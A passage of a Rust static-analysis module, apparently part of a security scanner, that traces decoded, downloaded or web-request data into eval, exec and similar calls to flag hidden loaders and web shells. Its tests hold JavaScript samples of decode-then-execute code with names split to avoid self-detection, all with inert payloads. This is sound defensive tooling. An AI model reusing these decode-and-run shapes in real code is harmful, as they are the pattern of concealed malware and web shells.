        let next = skip_space(self.data, at);
        self.data.get(next).is_some_and(|b| matches!(b, b'.' | b'?' | b'+' | b'&' | b'|'))
            || self.data[next..].starts_with(b"->")
    }

    fn walk(&mut self, env: &Env<'a>, start: usize, mode: Mode) -> Option<Flow> {
        let d = self.data;
        let syn = self.lang.syntax;
        let limit = match mode {
            Mode::Until(stop) => stop,
            _ => d.len(),
        };
        let mut frames: Vec<Frame> = vec![Frame::new(Shape::Open)];
        let mut i = start;
        let first_only = mode == Mode::Call { first: true };
        let calls = matches!(mode, Mode::Call { .. });
        if calls {
            frames.push(Frame::new(Shape::Open));
            i += 1;
        }
        let (mut last, mut closed, mut commas, mut steps) = (b'(', 0usize, 0usize, 0usize);
        let mut program = Program::None;
        let mut skip_next = false;
        let mut owner: &[u8] = b"";
        while i < limit && steps < MAX_WALK && self.budget > 0 {
            steps += 1;
            self.budget -= 1;
            let b = d[i];
            let base = frames.len() == 1;
            let top = frames.len() - 1;
            if b.is_ascii_whitespace() {
                if b == b'\n'
                    && base
                    && syn.newline_ends
                    && !matches!(mode, Mode::Until(_) | Mode::Inside)
                    && !self.line_goes_on(last, i)
                {
                    break;
                }
                i += 1;
                continue;
            }
            if (syn.slash && b == b'/' && d.get(i + 1) == Some(&b'/'))
                || (syn.hash && b == b'#' && d.get(i + 1) != Some(&b'['))
                || (syn.quote_comment && b == b'\'')
            {
                while i < limit && d[i] != b'\n' {
                    i += 1;
                    self.budget = self.budget.saturating_sub(1);
                }
                continue;
            }
            if syn.slash && b == b'/' && d.get(i + 1) == Some(&b'*') {
                i += 2;
                while i < limit && !d[i..].starts_with(b"*/") {
                    i += 1;
                    self.budget = self.budget.saturating_sub(1);
                }
                i += 2;
                continue;
            }
            if syn.regex && b == b'/' && !(is_word(last) || matches!(last, b')' | b']' | b'"' | b'\'' | b'`')) {
                if let Some(end) = self.regex_end(i, limit) {
                    frames[top].started = true;
                    last = b')';
                    i = end;
                    continue;
                }
            }
            if matches!(b, b'"' | b'\'' | b'`') {
                self.settle(&mut frames[top], i);
                skip_next = false;
                let (from, to, end) = self.string_end(i, limit);
                let text = &d[from..to];
                let f = &mut frames[top];
                if !f.started {
                    f.literal = true;
                    f.url = text.starts_with(b"http://") || text.starts_with(b"https://");
                }
                f.started = true;
                if text.len() <= 12 {
                    let t = String::from_utf8_lossy(text).to_ascii_lowercase();
                    f.encoding |= ENCODINGS.contains(&t.trim());
                }
                let receiver = !syn.dot_joins && d.get(skip_space(d, end)) == Some(&b'.');
                if closed == 0 && !receiver && !text.trim_ascii().is_empty() {
                    let found = if syn.live_quotes.contains(&b) {
                        self.budget = self.budget.saturating_sub(text.len());
                        self.inside_string(env, from, to)
                    } else {
                        None
                    };
                    match found {
                        Some((flow, head)) => {
                            let before = if head { program } else { Self::classify(program, text) };
                            let lead = flow.lead && Self::leads(before, commas);
                            if !frames[top].muted {
                                frames[top].held = stronger(frames[top].held, Some(Flow { lead, ..flow }));
                            }
                            if head {
                                program = Program::Other;
                            }
                        }
                        None => program = Self::classify(program, text),
                    }
                }
                last = b;
                i = end.max(i + 1);
                continue;
            }
            let ruby_var = b == b'@' && syn.bare && d.get(i + 1).is_some_and(|c| is_word(*c));
            if is_word(b) || ruby_var {
                let end = word_end(d, i + usize::from(ruby_var));
                let word = &d[i..end];
                if word.len() <= 3 && matches!(d.get(end), Some(b'"' | b'\'')) && !GROUPING.contains(&word) {
                    i = end;
                    continue;
                }
                self.settle(&mut frames[top], i);
                frames[top].started = true;
                if let Some(m) = self.mark_at(i) {
                    let next = skip_space(d, m.end);
                    let lead = Self::leads(program, commas);
                    if d.get(next) == Some(&b'(') {
                        if frames.len() >= MAX_FRAMES {
                            break;
                        }
                        frames.push(Frame { lead, ..Frame::new(Shape::Source(m.kind, m.need)) });
                        closed += 1;
                        i = next + 1;
                        last = b'(';
                    } else {
                        if m.need == Need::Nothing && !skip_next {
                            frames[top].value = Some(Flow { kind: m.kind, lead });
                        }
                        i = m.end.max(end);
                        last = b'a';
                    }
                    skip_next = false;
                    continue;
                }
                let next = skip_space(d, end);
                if syn.kwargs
                    && !base
                    && d.get(next) == Some(&b'=')
                    && d.get(next + 1) != Some(&b'=')
                    && !matches!(word, b"args" | b"source")
                {
                    frames[top].muted = true;
                    i = next + 1;
                    last = b'=';
                    continue;
                }
                if let Some((flow, stop)) = self.path_flow(env, i) {
                    if !skip_next {
                        let lead = flow.lead && Self::leads(program, commas);
                        frames[top].value = Some(Flow { lead, ..flow });
                    }
                    skip_next = false;
                    last = b'a';
                    i = stop;
                    continue;
                }
                skip_next = SKIPS_NEXT.contains(&word);
                last = if GROUPING.contains(&word) { b',' } else { b'a' };
                if d.get(next) == Some(&b'(') && !GROUPING.contains(&word) {
                    if frames.len() >= MAX_FRAMES {
                        break;
                    }
                    let open = self.through.contains(word) && !PARSERS.contains(&owner);
                    let mut f = Frame::new(if open { Shape::Open } else { Shape::Closed });
                    f.encodes = word == b"toString";
                    frames.push(f);
                    closed += usize::from(!open);
                    i = next + 1;
                    last = b'(';
                } else {
                    i = end;
                }
                owner = word;
                continue;
            }
            if b == b'.' && syn.dot_joins {
                self.settle(&mut frames[top], i);
                last = b'.';
                i += 1;
                continue;
            }
            if b == b'.' || d[i..].starts_with(b"?.") || d[i..].starts_with(b"->") || d[i..].starts_with(b"!!.") {
                if b == b'.' {
                    if let Some(m) = self.mark_at(i) {
                        frames[top].value = Some(Flow { kind: m.kind, lead: Self::leads(program, commas) });
                        frames[top].started = true;
                        last = b')';
                        i = m.end;
                        continue;
                    }
                }
                let dot = match b {
                    b'.' => i + 1,
                    b'!' => i + 3,
                    _ => i + 2,
                };
                let name = skip_space(d, dot);
                let end = word_end(d, name);
                if end == name || self.mark_at(name).is_some() {
                    last = b'.';
                    i = dot;
                    continue;
                }
                let word = &d[name..end];
                let receiver = frames[top].value.take();
                let open = self.through.contains(word) && !PARSERS.contains(&owner);
                let next = skip_space(d, end);
                if d.get(next) == Some(&b'(') {
                    if frames.len() >= MAX_FRAMES {
                        break;
                    }
                    let mut f = Frame::new(if open { Shape::Open } else { Shape::Closed });
                    f.encodes = word == b"toString";
                    f.receiver = receiver;
                    frames.push(f);
                    closed += usize::from(!open);
                    last = b'(';
                    i = next + 1;
                } else {
                    if open {
                        frames[top].value = receiver;
                    }
                    last = b'a';
                    i = end;
                }
                owner = word;
                continue;
            }
            match b {
                b'(' | b'[' | b'{' => {
                    let operand = is_word(last) || matches!(last, b')' | b']' | b'"' | b'\'');
                    let mut f = Frame::new(Shape::Open);
                    if b == b'[' && operand {
                        f.shape = Shape::Index;
                        f.receiver = frames[top].value.take();
                    } else if b == b'(' && operand {
                        f.receiver = frames[top].value.take();
                        if f.receiver.is_none() {
                            f.shape = Shape::Closed;
                        }
                    } else if b == b'{' && !(last == b']' || (operand && self.lang.name == "Go")) {
                        if base && !matches!(mode, Mode::Until(_)) {
                            break;
                        }
                        self.settle(&mut frames[top], i);
                        f.shape = Shape::Closed;
                    } else {
                        self.settle(&mut frames[top], i);
                    }
                    frames[top].started = true;
                    if frames.len() >= MAX_FRAMES {
                        break;
                    }
                    closed += usize::from(f.shape != Shape::Open);
                    frames.push(f);
                }
                b')' | b']' | b'}' => {
                    if base {
                        break;
                    }
                    self.settle(&mut frames[top], i);
                    let done = frames[top];
                    frames.pop();
                    closed -= usize::from(done.shape != Shape::Open);
                    let up = frames.len() - 1;
                    if calls && up == 0 {
                        return done.held;
                    }
                    frames[up].value = done.result();
                }
                b',' => {
                    self.settle(&mut frames[top], i);
                    if base && matches!(mode, Mode::Assign) {
                        break;
                    }
                    if calls && first_only && frames.len() == 2 {
                        return frames[1].held;
                    }
                    if matches!(mode, Mode::Bare) && base {
                        break;
                    }
                    frames[top].muted = false;
                    commas += usize::from(closed == 0);
                }
                b';' => {
                    self.settle(&mut frames[top], i);
                    if base {
                        break;
                    }
                }
                _ => {
                    self.settle(&mut frames[top], i);
                    frames[top].started = true;
                    if matches!(b, b'=' | b'!' | b'<' | b'>') && d.get(i + 1) == Some(&b'=') {
                        i += 1;
                    }
                }
            }
            last = b;
            i += 1;
        }
        let at = i.min(limit);
        let lowest = usize::from(calls && frames.len() > 1);
        let bottom = &mut frames[lowest];
        if matches!(mode, Mode::Until(_)) {
            return bottom.value.or(bottom.held);
        }
        self.settle(bottom, at);
        bottom.held
    }
}

#[derive(Debug)]
struct Compiled {
    lang: &'static Lang,
    sources: Vec<Regex>,
    sinks: Vec<Regex>,
    aliases: Vec<Regex>,
    through: HashSet<&'static [u8]>,
}

fn build(text: &str) -> Result<Regex, regex::Error> {
    RegexBuilder::new(text).unicode(false).build()
}

fn contains(data: &[u8], needle: &str) -> bool {
    let needle = needle.as_bytes();
    match needle.first() {
        Some(first) => data.iter().enumerate().any(|(i, b)| b == first && data[i..].starts_with(needle)),
        None => true,
    }
}

fn stands_alone(data: &[u8], start: usize) -> bool {
    let head = &data[..start];
    if head.last().is_some_and(|b| is_word(*b) || *b == b'.') || head.ends_with(b"->") || head.ends_with(b"::") {
        return false;
    }
    let e = back_space(data, start, false);
    let before = &data[word_start(data, e)..e];
    !DEFINES.contains(&before)
}

fn commented(syn: Syntax, data: &[u8], at: usize) -> bool {
    let floor = at.saturating_sub(MAX_COMMENT_PREFIX);
    let Some(line) =
        data[floor..at].iter().rposition(|b| *b == b'\n').map(|p| floor + p + 1).or((floor == 0).then_some(0))
    else {
        return false;
    };
    let text = data[line..at].trim_ascii_start();
    let marked = (syn.slash && (text.starts_with(b"//") || text.starts_with(b"* ")))
        || (syn.hash && text.starts_with(b"#") && !text.starts_with(b"#["))
        || (syn.quote_comment && text.starts_with(b"'"));
    let inner = text.get(1..).unwrap_or_default();
    marked
        && !inner.iter().any(|b| matches!(b, b'"' | b'\'' | b'`'))
        && !inner.windows(2).any(|w| w == b"*/" || w == b"?>")
}

#[derive(Debug, Default)]
struct Target<'a> {
    names: Vec<&'a [u8]>,
    declared: bool,
    append: bool,
}

fn path_start(data: &[u8], end: usize) -> usize {
    let mut s = word_start(data, end);
    for _ in 0..3 {
        let head = &data[..s];
        let skip = if head.ends_with(b"->") {
            2
        } else if head.ends_with(b".") {
            1
        } else {
            break;
        };
        let up = word_start(data, s - skip);
        if up == s - skip {
            break;
        }
        s = up;
    }
    while s > 0 && data[s - 1] == b'@' {
        s -= 1;
    }
    s
}

fn target<'a>(lang: &Lang, data: &'a [u8], eq: usize) -> Option<Target<'a>> {
    let next = *data.get(eq + 1)?;
    let ends_line = lang.syntax.indent && matches!(next, b'\n' | b'\r');
    if eq == 0 || ends_line || matches!(next, b'=' | b'>' | b'~') {
        return None;
    }
    let mut out = Target::default();
    let mut e = eq;
    match data[eq - 1] {
        b'!' | b'<' | b'=' | b'~' => return None,
        b'+' | b'.' | b'|' | b'?' | b'&' => {
            out.append = true;
            while e > 0 && matches!(data[e - 1], b'+' | b'.' | b'|' | b'?' | b'&') && eq - e < 3 {
                e -= 1;
            }
        }
        b'-' | b'*' | b'/' | b'%' | b'^' => return None,
        b':' => {
            out.declared = true;
            e -= 1;
        }
        _ => {}
    }
    e = back_space(data, e, true);
    for (close, open) in [(b']', b'['), (b'>', b'<'), (b')', b'(')] {
        if e > 0 && data[e - 1] == close {
            let floor = e.saturating_sub(64);
            let at = floor + data[floor..e].iter().rposition(|b| *b == open)?;
            if close == b')' && at + 2 != e {
                return None;
            }
            out.append |= close == b']' && at + 2 != e;
            e = back_space(data, at, false);
        }
    }
    while e > 0 && matches!(data[e - 1], b'?' | b'!') {
        e -= 1;
    }
    let s = path_start(data, e);
    if s == e {
        return None;
    }
    let before = back_space(data, s, false);
    let head = &data[..before];
    if lang.annotated && head.ends_with(b":") && !head.ends_with(b"::") {
        let t = back_space(data, before - 1, false);
        let t = if t > 0 && data[t - 1] == b'?' { t - 1 } else { t };
        let n = path_start(data, t);
        let w = back_space(data, n, false);
        let label = &data[word_start(data, w)..w];
        let choice = n == t || label == b"case" || &data[n..t] == b"default" || data[..w].ends_with(b"?");
        if !choice {
            out.names.push(&data[n..t]);
            out.declared |= w < n;
            return Some(out);
        }
    } else if before < s {
        let w = word_start(data, before);
        let word = &data[w..before];
        if word == b"As" {
            let t = back_space(data, w, false);
            let t = if data[..t].ends_with(b"()") { t - 2 } else { t };
            out.names.push(&data[path_start(data, t)..t]);
            out.declared = true;
            return Some(out);
        }
        out.declared |= !matches!(word, b"" | b"return" | b"else" | b"in" | b"case")
            || head.last().is_some_and(|b| matches!(b, b']' | b'>' | b'*'));
    }
    let (mut s, mut e) = (s, e);
    if lang.name == "Go" {
        for _ in 0..4 {
            let b = back_space(data, s, false);
            if b == 0 || data[b - 1] != b',' {
                break;
            }
            let t = back_space(data, b - 1, false);
            let n = path_start(data, t);
            if n == t {
                break;
            }
            (s, e) = (n, t);
        }
    }
    out.names.push(&data[s..e]);
    Some(out)
}

fn params(data: &[u8], brace: usize, go: bool) -> Option<(usize, usize)> {
    let mut e = back_space(data, brace, true);
    let arrow = data[..e].ends_with(b"=>");
    if arrow {
        e = back_space(data, e - 2, true);
        if e > 0 && is_word(data[e - 1]) {
            return Some((word_start(data, e), e));
        }
    }
    let floor = e.saturating_sub(80);
    while e > floor && data[e - 1] != b')' {
        let b = data[e - 1];
        if !(is_word(b)
            || matches!(b, b' ' | b'\t')
            || matches!(b, b':' | b'<' | b'>' | b'[' | b']' | b'?' | b'.' | b',' | b'|' | b'*' | b'\\'))
        {
            return None;
        }
        e -= 1;
    }
    if e <= floor || e == 0 {
        return None;
    }
    let mut close = e - 1;
    let mut open = opening(data, close, 512)?;
    let before = back_space(data, open, true);
    if before > 0 && data[before - 1] == b')' && !arrow {
        close = before - 1;
        open = opening(data, close, 512)?;
    }
    if go {
        let line = data[..open]
            .iter()
            .rev()
            .take(512)
            .position(|b| *b == b'\n')
            .map_or(open.saturating_sub(512), |p| open - p);
        if !contains(&data[line..open], "func") {
            return None;
        }
    }
    let w = back_space(data, open, true);
    let word = &data[word_start(data, w)..w];
    (!CONTROL.contains(&word)).then_some((open + 1, close))
}

struct Sweep<'a, 'r> {
    walker: Walker<'a, 'r>,
    env: Env<'a>,
    blocks: Vec<u32>,
    functions: Vec<usize>,
    next_block: u32,
    defs: Vec<usize>,
    line: usize,
    hits: Vec<(Kind, Act, usize)>,
}

impl<'a> Sweep<'a, '_> {
    fn indent(&self) -> usize {
        let d = self.walker.data;
        let mut i = self.line;
        while i < d.len() && matches!(d[i], b' ' | b'\t') && i - self.line < 512 {
            i += 1;
        }
        i - self.line
    }

    fn close_defs(&mut self) {
        if self.defs.is_empty() {
            return;
        }
        let indent = self.indent();
        while self.defs.last().is_some_and(|d| *d >= indent) {
            self.defs.pop();
            self.env.leave(self.defs.len());
        }
    }

    fn shadow(&mut self, from: usize, to: usize, depth: usize) {
        if self.env.live == 0 {
            return;
        }
        let d = self.walker.data;
        let mut i = from;
        while i < to {
            if is_word(d[i]) {
                let e = word_end(d, i).min(to);
                let name = &d[i..e];
                if self.env.get(name, i).is_some() {
                    self.env.put(name, Entry { depth, level: 0, block: 0, flow: None });
                }
                i = e;
            } else {
                i += 1;
            }
        }
    }

    fn open_block(&mut self, at: usize) {
        let d = self.walker.data;
        self.next_block = self.next_block.wrapping_add(1);
        self.blocks.push(self.next_block);
        let depth = self.blocks.len();
        if let Some((from, to)) = params(d, at, self.walker.lang.name == "Go") {
            self.functions.push(depth);
            self.shadow(from, to, depth);
        }
    }

    fn close_block(&mut self) {
        if self.functions.last() == Some(&self.blocks.len()) {
            self.functions.pop();
        }
        self.blocks.pop();
        self.env.leave(self.blocks.len());
    }

    fn arrow(&mut self, eq: usize) {
        if self.env.live == 0 {
            return;
        }
        let d = self.walker.data;
        let body = skip_space(d, eq + 2);
        if d.get(body) == Some(&b'{') {
            return;
        }
        let Some((from, to)) = params(d, eq + 2, false) else { return };
        let limit = d.len().min(eq + 512);
        let until = d[eq..limit].iter().position(|b| *b == b';').map_or(limit, |p| eq + p);
        self.env.arrows.retain(|(_, u)| *u > eq);
        let mut i = from;
        while i < to && self.env.arrows.len() < 64 {
            let e = word_end(d, i).min(to);
            if e > i && self.env.get(&d[i..e], i).is_some() {
                self.env.arrows.push((&d[i..e], until));
            }
            i = e.max(i + 1);
        }
    }

    fn assign(&mut self, eq: usize) {
        let lang = self.walker.lang;
        let d = self.walker.data;
        if d.get(eq + 1) == Some(&b'>') {
            if !lang.syntax.indent {
                self.arrow(eq);
            }
            return;
        }
        let near = self.walker.marks.partition_point(|m| m.start <= eq);
        let source_ahead = self.walker.marks.get(near).is_some_and(|m| m.start - eq < (1 << 20));
        if self.env.live == 0 && !source_ahead {
            return;
        }
        let Some(t) = target(lang, d, eq) else { return };
        if lang.syntax.indent {
            self.close_defs();
        }
        let flow = self.walker.walk(&self.env, eq + 1, Mode::Assign);
        let (depth, level, block) = if lang.syntax.indent {
            (self.defs.len(), self.indent(), 0)
        } else {
            (self.blocks.len(), self.blocks.len(), self.blocks.last().copied().unwrap_or(0))
        };
        let function = if lang.syntax.indent { depth } else { self.functions.last().copied().unwrap_or(0) };
        for name in t.names {
            let dotted = name.contains(&b'.') || name.starts_with(b"@") || name.windows(2).any(|w| w == b"->");
            let head = name.iter().take_while(|b| **b != b'.').count();
            if let Some(flow) = flow {
                let known = self.env.names.get(name).and_then(|l| l.last()).map(|e| e.depth);
                let place = if dotted && (head >= 3 || name.starts_with(b"@")) {
                    0
                } else if lang.syntax.function_vars {
                    function
                } else if t.declared {
                    depth
                } else if let Some(k) = known {
                    k
                } else if head >= 3 {
                    0
                } else {
                    function
                };
                self.env.put(name, Entry { depth: place, level, block, flow: Some(flow) });
                continue;
            }
            if t.append || self.env.live == 0 {
                continue;
            }
            let Some(e) = self.env.names.get(name).and_then(|l| l.last()) else { continue };
            if t.declared && depth > e.depth && !lang.syntax.function_vars {
                self.env.put(name, Entry { depth, level, block, flow: None });
            } else if level < e.level || (level == e.level && block == e.block) {
                self.env.clear(name);
            }
        }
    }

    fn statement_start(&self, at: usize) -> usize {
        let d = self.walker.data;
        let floor = at.saturating_sub(2048);
        let mut s = at;
        for _ in 0..8 {
            while s > floor && !matches!(d[s - 1], b'\n' | b';') {
                s -= 1;
            }
            let text = d[s..at].trim_ascii_start();
            let joined = text.is_empty() || text.starts_with(b"|>") || text.starts_with(b".");
            if !joined || s <= floor || d[s - 1] == b';' {
                break;
            }
            s -= 1;
        }
        let mut i = s;
        let mut start = s;
        while i < at {
            if d[i] == b'=' && i > s && d.get(i + 1) != Some(&b'=') && !matches!(d[i - 1], b'=' | b'!' | b'<' | b'>') {
                start = i + 1;
                break;
            }
            if matches!(d[i], b'"' | b'\'') {
                break;
            }
            i += 1;
        }
        start
    }

    fn call(&mut self, c: Call) {
        let d = self.walker.data;
        let syn = self.walker.lang.syntax;
        if self.env.live == 0 && self.walker.marks.is_empty() {
            return;
        }
        if syn.indent {
            self.close_defs();
        }
        let next = skip_space(d, c.end);
        let paren = d.get(next) == Some(&b'(');
        let flow = match c.policy {
            Policy::Always => Some(Flow { kind: Kind::Request, lead: true }),
            Policy::Dynamic => {
                let name = &d[c.start..word_end(d, c.start)];
                match self.env.get(name, c.start) {
                    Some(f) if f.kind == Kind::Request => {
                        let args = self.walker.walk(&self.env, c.end - 1, Mode::Call { first: false });
                        args.filter(|a| a.kind == Kind::Request)
                    }
                    other => other,
                }
            }
            Policy::Receiver => {
                let from = self.statement_start(c.start);
                self.walker.walk(&self.env, from, Mode::Until(c.start))
            }
            Policy::Assign => {
                (d.get(c.end) != Some(&b'=')).then(|| self.walker.walk(&self.env, c.end, Mode::Assign)).flatten()
            }
            _ if d[c.end - 1] == b',' => self.walker.walk(&self.env, c.end, Mode::Inside),
            _ if paren => self.walker.walk(&self.env, next, Mode::Call { first: c.policy == Policy::First }),
            _ if syn.bare && matches!(d.get(c.end), Some(b' ')) && !matches!(d.get(next), Some(b'=' | b'{' | b'.')) => {
                self.walker.walk(&self.env, next, Mode::Bare)
            }
            _ => None,
        };
        let Some(flow) = flow else { return };
        if c.act == Act::Command && !flow.lead {
            return;
        }
        if commented(syn, d, c.start) || self.hits.iter().any(|(k, a, _)| *k == flow.kind && *a == c.act) {
            return;
        }
        self.hits.push((flow.kind, c.act, c.start));
    }

    fn run(&mut self, calls: &[Call]) {
        let d = self.walker.data;
        let indent = self.walker.lang.syntax.indent;
        let mut next = 0;
        for (i, b) in d.iter().enumerate() {
            while next < calls.len() && calls[next].start == i {
                self.call(calls[next]);
                next += 1;
                if self.hits.len() >= MAX_HITS {
                    return;
                }
            }
            match b {
                b'=' => self.assign(i),
                b'{' if !indent => self.open_block(i),
                b'}' if !indent => self.close_block(),
                b'\n' if indent => {
                    self.line = i + 1;
                    self.definition();
                }
                _ => {}
            }
        }
    }

    fn definition(&mut self) {
        let d = self.walker.data;
        let indent = self.indent();
        let at = self.line + indent;
        let rest = &d[at.min(d.len())..];
        let head = rest.strip_prefix(b"async ").unwrap_or(rest);
        if !(head.starts_with(b"def ") || head.starts_with(b"class ")) || self.defs.len() > 256 {
            return;
        }
        self.close_defs();
        self.defs.push(indent);
        let limit = rest.len().min(512);
        if let Some(open) = rest[..limit].iter().position(|b| *b == b'(') {
            let close = rest[open..limit].iter().position(|b| *b == b')').map_or(limit, |p| open + p);
            self.shadow(at + open, at + close, self.defs.len());
        }
    }
}

#[derive(Debug)]
pub struct DecodedRules {
    langs: Vec<Compiled>,
}

impl DecodedRules {
    pub fn new() -> Result<Self, regex::Error> {
        let all = |list: Vec<&str>| list.into_iter().map(build).collect::<Result<Vec<_>, _>>();
        let langs = LANGS
            .iter()
            .map(|lang| {
                Ok(Compiled {
                    lang,
                    sources: all(lang.sources.iter().map(|s| s.pattern).collect())?,
                    sinks: all(lang.sinks.iter().map(|s| s.pattern).collect())?,
                    aliases: all(lang.aliases.iter().map(|a| a.pattern).collect())?,
                    through: lang.through.iter().map(|t| t.as_bytes()).collect(),
                })
            })
            .collect::<Result<_, regex::Error>>()?;
        Ok(Self { langs })
    }

    pub fn analyze(&self, lower_name: &str, data: &[u8]) -> Vec<Hit> {
        let Some((_, ext)) = lower_name.rsplit_once('.') else { return vec![] };
        match self.langs.iter().find(|c| c.lang.exts.contains(&ext)) {
            Some(c) => c.analyze(data),
            None => vec![],
        }
    }
}

impl Compiled {
    fn found_aliases(&self, data: &[u8], decoders: bool) -> Vec<(String, Role)> {
        let mut out: Vec<(String, Role)> = Vec::new();
        for (re, a) in self.aliases.iter().zip(self.lang.aliases) {
            if matches!(a.role, Role::Decoder { .. }) != decoders {
                continue;
            }
            for c in re.captures_iter(data).take(MAX_ALIASES) {
                let Some(name) = c.get(1).map(|m| m.as_bytes()).filter(|n| n.len() <= 60) else { continue };
                if let Ok(name) = std::str::from_utf8(name) {
                    out.push((name.to_string(), a.role));
                }
            }
        }
        out.truncate(MAX_ALIASES * 2);
        out
    }

    fn marks(&self, data: &[u8], aliases: &[(String, Role)]) -> Vec<Mark> {
        let mut marks = Vec::new();
        let mut add = |re: &Regex, need: Need, kind: Kind| {
            for m in re.find_iter(data).take(MAX_MARKS) {
                marks.push(Mark { start: m.start(), end: m.end(), need, kind });
            }
        };
        for (re, s) in self.sources.iter().zip(self.lang.sources) {
            add(re, s.need, s.kind);
        }
        for (name, role) in aliases {
            if let Role::Decoder { suffix, need } = role {
                if let Ok(re) = build(&format!(r"\b{}{suffix}\b", regex::escape(name))) {
                    add(&re, *need, Kind::Decoded);
                }
            }
        }
        marks.sort_by_key(|m| (m.start, std::cmp::Reverse(m.end)));
        marks.dedup_by_key(|m| m.start);
        marks
    }

    fn calls(&self, data: &[u8], aliases: &[(String, Role)]) -> Vec<Call> {
        let mut calls = Vec::new();
        let known = |name: &[u8]| {
            self.lang.modules.iter().any(|m| m.as_bytes() == name)
                || aliases.iter().any(|(n, r)| matches!(r, Role::Module) && n.as_bytes() == name)
        };
        for (re, s) in self.sinks.iter().zip(self.lang.sinks) {
            if !contains(data, s.requires) {
                continue;
            }
            let fits = |start: usize| match s.place {
                Place::Anywhere => true,
                Place::Free => stands_alone(data, start),
                Place::Module => known(&data[start..word_end(data, start)]),
            };
            let found = re.find_iter(data).filter(|m| fits(m.start())).take(MAX_MARKS);
            calls.extend(found.map(|m| Call { start: m.start(), end: m.end(), policy: s.policy, act: s.act }));
        }
        for (name, role) in aliases {
            let (policy, act) = match role {
                Role::Command => (Policy::Command, Act::Command),
                Role::Code => (Policy::First, Act::Code),
                _ => continue,
            };
            let Ok(re) = build(&format!(r"\b{}\b", regex::escape(name))) else { continue };
            let found = re.find_iter(data).filter(|m| stands_alone(data, m.start())).take(MAX_MARKS);
            calls.extend(found.map(|m| Call { start: m.start(), end: m.end(), policy, act }));
        }
        calls.sort_by_key(|c| (c.start, c.end));
        calls
    }

    fn analyze(&self, data: &[u8]) -> Vec<Hit> {
        let marks = self.marks(data, &self.found_aliases(data, true));
        if marks.is_empty() {
            return vec![];
        }
        let calls = self.calls(data, &self.found_aliases(data, false));
        if calls.is_empty() {
            return vec![];
        }
        let walker =
            Walker { lang: self.lang, through: &self.through, data, marks: &marks, budget: data.len() * 8 + (1 << 18) };
        let mut sweep = Sweep {
            walker,
            env: Env::default(),
            blocks: vec![],
            functions: vec![],
            next_block: 0,
            defs: vec![],
            line: 0,
            hits: vec![],
        };
        sweep.run(&calls);
        sweep.hits.iter().map(|(kind, act, at)| self.hit(*kind, *act, super::rules::line_of(data, *at))).collect()
    }

    fn hit(&self, kind: Kind, act: Act, line: usize) -> Hit {
        let end = match act {
            Act::Code => "runs it as code",
            Act::Command => "runs it as a command",
            Act::Load => "loads it as a program",
        };
        let lang = self.lang.name;
        let (desc, score) = match kind {
            Kind::Decoded => (format!("unpacks hidden (encoded) data and {end} ({lang})"), CODE_SCORE),
            Kind::Fetched => (format!("downloads text and {end} ({lang})"), CODE_SCORE),
            Kind::Request => (format!("web shell: takes text from a web request and {end} ({lang})"), WEB_SHELL_SCORE),
        };
        Hit { desc, score, line }
    }
}

#[cfg(test)]
mod tests {
    use super::DecodedRules;
    use crate::devguard::rules::CodeRules;
    use std::sync::OnceLock;
    use std::time::Instant;

    const WORDS: &[(&str, &[&str])] = &[
        ("<EV>", &["ev", "al"]),
        ("<EX>", &["ex", "ec"]),
        ("<AT>", &["at", "ob"]),
        ("<BF>", &["Buf", "fer.from"]),
        ("<CP>", &["child", "_process"]),
        ("<FN>", &["Func", "tion"]),
        ("<PD>", &["base64", "_decode"]),
        ("<GZ>", &["gz", "inflate"]),
        ("<SY>", &["sys", "tem"]),
        ("<GET>", &["$_", "GET"]),
        ("<POST>", &["$_", "POST"]),
        ("<B6>", &["b64", "decode"]),
        ("<R6>", &["Base64.", "decode64"]),
        ("<UP>", &["un", "pack1('m0')"]),
        ("<J6>", &["Base64.get", "Decoder().decode"]),
        ("<RT>", &["Runtime.get", "Runtime().exec"]),
        ("<PB>", &["Process", "Builder"]),
        ("<DC>", &["define", "Class"]),
        ("<N6>", &["Convert.From", "Base64String"]),
        ("<AL>", &["Assembly", ".Load"]),
        ("<PS>", &["Process", ".Start"]),
        ("<G6>", &["base64.StdEncoding.", "DecodeString"]),
        ("<GC>", &["exec.", "Command"]),
        ("<D6>", &["base64", ".decode"]),
        ("<DR>", &["Process", ".run"]),
        ("<ML>", &["marshal", ".loads"]),
        ("<ZD>", &["zlib", ".decompress"]),
    ];

    fn rules() -> &'static CodeRules {
        static RULES: OnceLock<CodeRules> = OnceLock::new();
        RULES.get_or_init(|| CodeRules::new().unwrap())
    }

    fn fill(text: &str) -> String {
        WORDS.iter().fold(text.replace("<SP>", &" ".repeat(90)), |t, (k, v)| t.replace(k, &v.concat()))
    }

    fn total(name: &str, text: &str) -> u32 {
        rules().analyze(name, fill(text).as_bytes()).iter().map(|h| h.score).sum()
    }

    fn bad(name: &str, list: &[&str]) {
        for text in list {
            let score = total(name, text);
            assert!(score >= 50, "{name} missed ({score}): {text}");
        }
    }

    fn good(name: &str, list: &[&str]) {
        for text in list {
            let hits = rules().analyze(name, fill(text).as_bytes());
            assert!(hits.is_empty(), "{name} false alarm: {text}\n{hits:?}");
        }
    }

    #[test]
    fn source_of_this_file_is_clean() {
        let hits = rules().analyze("decoded.rs", include_str!("decoded.rs").as_bytes());
        assert!(hits.is_empty(), "{hits:?}");
        for name in ["decoded.js", "decoded.py", "decoded.php", "decoded.java"] {
            let score: u32 = rules().analyze(name, include_str!("decoded.rs").as_bytes()).iter().map(|h| h.score).sum();
            assert!(score < 50, "{name}");
        }
    }

    #[test]
    fn javascript_decoded_then_run() {
        bad(
            "a.js",
            &[
                "const c = <AT>('eA==');\n<EV>(c);",
                "let a = <BF>(blob, 'base64').toString('utf8');\nlet b = a.trim();\nlet d = b;\nnew <FN>('x', d)();",
                "const s = <BF>(h, 'hex').toString(); require('vm').runInThisContext(s);",
                "const { <EX> } = require('<CP>');\nconst cmd = <BF>('eA==', 'base64').toString();\n<EX>(cmd, () => {});",
                "const cp = require('node:<CP>');\nconst cmd = <AT>('eA==');\ncp.<EX>Sync(cmd);",
                "import { spawn } from '<CP>';\nconst c = <AT>(x);\nspawn('sh', ['-c', c], { detached: true });",
                "import * as run from '<CP>';\nrun.<EX>(<AT>(x));",
                "const { promisify } = require('util');\nconst cp = require('<CP>');\nconst go = promisify(cp.<EX>);\nawait go(<AT>(x));",
                "let code;\nfunction load() { code = <AT>(x); }\nfunction go() { <EV>(code); }",
                "this.src = <AT>(x);\nthis.go = function () { (0, <EV>)(this.src); };",
                "const d = s => <BF>(s, 'base64').toString();\n<EV>(d('eA=='));",
                "const un = <AT>;\nconst p = un('eA==');\nwindow.<EV>(p);",
                "var p = <AT>(x); if (y) { p = ''; }\n<EV>(`${p}`);",
